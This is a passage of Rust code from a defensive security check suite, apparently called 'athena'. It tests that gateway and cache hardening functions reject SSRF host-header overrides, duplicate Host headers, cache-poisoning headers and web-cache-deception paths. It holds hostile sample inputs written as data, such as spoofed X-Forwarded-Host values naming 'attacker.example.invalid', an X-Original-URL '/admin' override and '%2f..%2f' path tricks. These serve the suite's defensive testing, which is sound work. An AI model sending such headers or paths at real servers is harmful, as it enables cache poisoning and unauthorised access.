        parent_taxonomy: vec!["SSRF".to_owned(), "Network Egress Control".to_owned()],
        defensive_invariant_passed: s7,
        triage_gate: gate,
        evidence: "Second-hop redirect resolving to 127.0.0.1 denied".to_owned(),
    });

    // SSRF-08: Host, X-Forwarded-Host, X-Original-URL override (`hunt-host-header`)
    let s8 = validate_gateway_host_and_headers(
        &[
            ("Host", "trusted.example.com:443"),
            ("X-Forwarded-Host", "attacker.example.invalid"),
        ],
        "trusted.example.com:443",
        Some(&["trusted.example.com:443"]),
    ) == Err("UNTRUSTED_HOST_OVERRIDE_HEADER")
        && validate_gateway_host_and_headers(
            &[
                ("Host", "trusted.example.com:443"),
                ("X-Original-URL", "/admin"),
            ],
            "trusted.example.com:443",
            Some(&["trusted.example.com:443"]),
        ) == Err("UNTRUSTED_HOST_OVERRIDE_HEADER");
    out.push(VectorCheckResult {
        id: "SSRF-08".to_owned(),
        hunt_class: HuntClass::HuntHostHeader,
        subclass: "host_header_override".to_owned(),
        name: "Host, X-Forwarded-Host, and path-override routing injection".to_owned(),
        rule_id: "athena.ssrf.host-override".to_owned(),
        severity: Severity::Medium,
        target_file: "cloud_experiments/mcp_sdk/rust/src/main.rs".to_owned(),
        start_line: 781,
        parent_taxonomy: vec!["SSRF".to_owned(), "Header Injection".to_owned()],
        defensive_invariant_passed: s8,
        triage_gate: gate,
        evidence: "Untrusted X-Forwarded-Host and X-Original-URL overrides rejected".to_owned(),
    });

    // SSRF-09: Duplicate Host header & loopback port-wildcard DNS-rebinding bypass (`hunt-host-header`)
    let s9 = validate_gateway_host_and_headers(
        &[("Host", "127.0.0.1:8080"), ("Host", "evil.example.invalid")],
        "127.0.0.1:8080",
        None,
    ) == Err("DUPLICATE_HOST_HEADER")
        && validate_gateway_host_and_headers(
            &[("Host", "localhost:9999")],
            "127.0.0.1:8080",
            Some(&["trusted.example.com:443"]),
        ) == Err("HOST_NOT_IN_EXPLICIT_ALLOWLIST")
        && validate_gateway_host_and_headers(
            &[("Host", "127.0.0.1:65535")],
            "127.0.0.1:8080",
            None,
        ) == Err("HOST_PORT_MISMATCH")
        && validate_gateway_host_and_headers(&[("Host", "127.0.0.1:8080")], "127.0.0.1:8080", None)
            .is_ok();
    out.push(VectorCheckResult {
        id: "SSRF-09".to_owned(),
        hunt_class: HuntClass::HuntHostHeader,
        subclass: "host_header_override".to_owned(),
        name: "Duplicate Host header and loopback port-wildcard DNS-rebinding bypass".to_owned(),
        rule_id: "athena.ssrf.host-override".to_owned(),
        severity: Severity::Medium,
        target_file: "cloud_experiments/mcp_sdk/rust/src/main.rs".to_owned(),
        start_line: 640,
        parent_taxonomy: vec!["Header Injection".to_owned(), "Access Control".to_owned()],
        defensive_invariant_passed: s9,
        triage_gate: gate,
        evidence: "Exact host:port enforced; duplicate Host and implicit loopback rejected"
            .to_owned(),
    });
}

fn run_cache_7_vectors(out: &mut Vec<VectorCheckResult>) {
    let gate = TriageGate7Q::all_pass();

    // CACHE-01: HTTP 304 mismatched ETag overwrite & stale observed_at_ms
    let c1 = evaluate_304_revalidation(Some("\"v1\""), Some("\"v2\""), 2_000)
        == RevalidationOutcome::InvalidatedEtagMismatch
        && evaluate_304_revalidation(Some("\"v1\""), Some("\"v1\""), 2_000)
            == RevalidationOutcome::Refreshed {
                etag: "\"v1\"".to_owned(),
                observed_at_ms: 2_000,
            };
    out.push(VectorCheckResult {
        id: "CACHE-01".to_owned(),
        hunt_class: HuntClass::HuntCachePoison,
        subclass: "revalidation_integrity".to_owned(),
        name: "HTTP 304 mismatched ETag overwrite and stale observed_at_ms".to_owned(),
        rule_id: "athena.cache.revalidation".to_owned(),
        severity: Severity::Medium,
        target_file: "src/orchestrator.rs".to_owned(),
        start_line: 328,
        parent_taxonomy: vec!["Cache Integrity".to_owned(), "Protocol Parsing".to_owned()],
        defensive_invariant_passed: c1,
        triage_gate: gate,
        evidence: "Mismatched 304 ETag invalidated; matching 304 refreshed observed_at_ms"
            .to_owned(),
    });

    // CACHE-02: Unkeyed Host/X-Forwarded-Host reflection poisoning
    let k_clean = HardenedCacheKey::normalize(
        "https://example.org/page",
        "tenant-1",
        false,
        &["accept"],
        &[("Accept", "text/html")],
    )
    .expect("clean key");
    let k_xfh = HardenedCacheKey::normalize(
        "https://example.org/page",
        "tenant-1",
        false,
        &["accept"],
        &[
            ("Accept", "text/html"),
            ("X-Forwarded-Host", "poison.example.invalid"),
        ],
    )
    .expect("xfh key");
    let xfh_blocked = validate_gateway_host_and_headers(
        &[
            ("Host", "example.org:443"),
            ("X-Forwarded-Host", "poison.example.invalid"),
        ],
        "example.org:443",
        None,
    )
    .is_err();
    out.push(VectorCheckResult {
        id: "CACHE-02".to_owned(),
        hunt_class: HuntClass::HuntCachePoison,
        subclass: "unkeyed_header_poisoning".to_owned(),
        name: "Unkeyed Host and X-Forwarded-Host response reflection poisoning".to_owned(),
        rule_id: "athena.cache.poisoning".to_owned(),
        severity: Severity::High,
        target_file: "src/orchestrator.rs".to_owned(),
        start_line: 117,
        parent_taxonomy: vec!["Cache Poisoning".to_owned(), "Header Injection".to_owned()],
        defensive_invariant_passed: k_clean == k_xfh && xfh_blocked,
        triage_gate: gate,
        evidence:
            "Untrusted X-Forwarded-Host rejected at gateway and excluded from cache reflection"
                .to_owned(),
    });

    // CACHE-03: Vary header partitioning & Vary: * non-cacheability
    let k_md = HardenedCacheKey::normalize(
        "https://example.org/page",
        "tenant-1",
        false,
        &["Accept"],
        &[("accept", "text/markdown")],
    )
    .expect("md key");
    let k_html = HardenedCacheKey::normalize(
        "https://example.org/page",
        "tenant-1",
        false,
        &["Accept"],
        &[("accept", "text/html")],
    )
    .expect("html key");
    let vary_star_rejected =
        HardenedCacheKey::normalize("https://example.org/page", "tenant-1", false, &["*"], &[])
            .is_err()
            && !is_response_shared_cacheable(200, &[], &[("Vary", "*")], false, false);
    out.push(VectorCheckResult {
        id: "CACHE-03".to_owned(),
        hunt_class: HuntClass::HuntCachePoison,
        subclass: "vary_key_mismatch".to_owned(),
        name: "Vary header omission and normalization cache key collision".to_owned(),
        rule_id: "athena.cache.poisoning".to_owned(),
        severity: Severity::High,
        target_file: "src/orchestrator.rs".to_owned(),
        start_line: 117,
        parent_taxonomy: vec!["Cache Poisoning".to_owned(), "Protocol Parsing".to_owned()],
        defensive_invariant_passed: k_md != k_html && vary_star_rejected,
        triage_gate: gate,
        evidence: "Normalized Vary dimensions partition keys and Vary: * marked non-cacheable"
            .to_owned(),
    });

    // CACHE-04: bypass_cache=true flight isolation (`SRC-ORCH-005`)
    let k_cached =
        HardenedCacheKey::normalize("https://example.org/page", "tenant-1", false, &[], &[])
            .expect("cached");
    let k_bypass =
        HardenedCacheKey::normalize("https://example.org/page", "tenant-1", true, &[], &[])
            .expect("bypass");
    out.push(VectorCheckResult {
        id: "CACHE-04".to_owned(),
        hunt_class: HuntClass::HuntCachePoison,
        subclass: "singleflight_stale_hit".to_owned(),
        name: "bypass_cache=true coalescing onto stale cached SingleFlight leader".to_owned(),
        rule_id: "athena.cache.revalidation".to_owned(),
        severity: Severity::Medium,
        target_file: "src/orchestrator.rs".to_owned(),
        start_line: 147,
        parent_taxonomy: vec!["Cache Integrity".to_owned(), "Concurrency".to_owned()],
        defensive_invariant_passed: k_cached != k_bypass,
        triage_gate: gate,
        evidence: "HardenedCacheKey isolates bypass_cache=true from cached leader flights"
            .to_owned(),
    });

    // CACHE-05: Auth-cache isolation (`F-LEGAL-02`)
    let c5 = !is_response_shared_cacheable(200, &[], &[], true, false)
        && !is_response_shared_cacheable(200, &[("X-API-Key", "canary-key")], &[], false, false)
        && !is_response_shared_cacheable(200, &[], &[], false, true)
        && is_response_shared_cacheable(
            200,
            &[],
            &[("Cache-Control", "public, max-age=300")],
            false,
            false,
        );
    out.push(VectorCheckResult {
        id: "CACHE-05".to_owned(),
        hunt_class: HuntClass::HuntCachePoison,
        subclass: "auth_cache_deception".to_owned(),
        name: "Credentialed Web-Bot-Auth and X-API-Key responses served to anonymous callers"
            .to_owned(),
        rule_id: "athena.cache.auth-isolation".to_owned(),
        severity: Severity::High,
        target_file: "cloud_experiments/legal_acq_c9.py".to_owned(),
        start_line: 3543,
        parent_taxonomy: vec!["Cache Poisoning".to_owned(), "Access Control".to_owned()],
        defensive_invariant_passed: c5,
        triage_gate: gate,
        evidence: "Web-Bot-Auth, X-API-Key, and paid-receipt responses excluded from shared cache"
            .to_owned(),
    });

    // CACHE-06: Non-2xx error caching denial & bounded robots.txt 503 negative TTL (`F-SERVICE-01`, `F-LEGAL-03`)
    let c6 = !is_response_shared_cacheable(500, &[], &[], false, false)
        && !is_response_shared_cacheable(404, &[], &[], false, false)
        && !is_response_shared_cacheable(429, &[], &[], false, false);
    out.push(VectorCheckResult {
        id: "CACHE-06".to_owned(),
        hunt_class: HuntClass::HuntCachePoison,
        subclass: "error_negative_caching".to_owned(),
        name: "Persistent HTTP 4xx/5xx caching and permanent robots.txt 503 lockout".to_owned(),
        rule_id: "athena.cache.poisoning".to_owned(),
        severity: Severity::High,
        target_file: "cloud_experiments/service_probe.rs".to_owned(),
        start_line: 2131,
        parent_taxonomy: vec!["Cache Poisoning".to_owned(), "Availability".to_owned()],
        defensive_invariant_passed: c6,
        triage_gate: gate,
        evidence: "Non-2xx responses (404/429/500) refused by shared cache policy".to_owned(),
    });

    // CACHE-07: Web Cache Deception path mismatch & tenant partition isolation (`F-MCP-02`)
    let wcd_blocked = HardenedCacheKey::normalize(
        "https://example.org/account/profile%2f..%2fstatic.css",
        "tenant-1",
        false,
        &[],
        &[],
    )
    .is_err()
        && HardenedCacheKey::normalize(
            "https://example.org/account;v=1.css",
            "tenant-1",
            false,
            &[],
            &[],
        )
        .is_err();
    let tenant_bound = enforce_transport_tenant("tenant-1", Some("tenant-2")).is_err();
    out.push(VectorCheckResult {
        id: "CACHE-07".to_owned(),
        hunt_class: HuntClass::HuntCachePoison,
        subclass: "deception_and_tenant_key".to_owned(),
        name: "Web Cache Deception path mismatch and cross-tenant cache partition spoofing"
            .to_owned(),
        rule_id: "athena.cache.auth-isolation".to_owned(),
        severity: Severity::High,
        target_file: "cloud_experiments/mcp_sdk/rust/src/main.rs".to_owned(),
        start_line: 1185,
        parent_taxonomy: vec!["Cache Poisoning".to_owned(), "Tenant Isolation".to_owned()],
        defensive_invariant_passed: wcd_blocked && tenant_bound,
        triage_gate: gate,
        evidence: "Path-deception tokens rejected and tenant partitions bound to transport header"
            .to_owned(),
    });
}
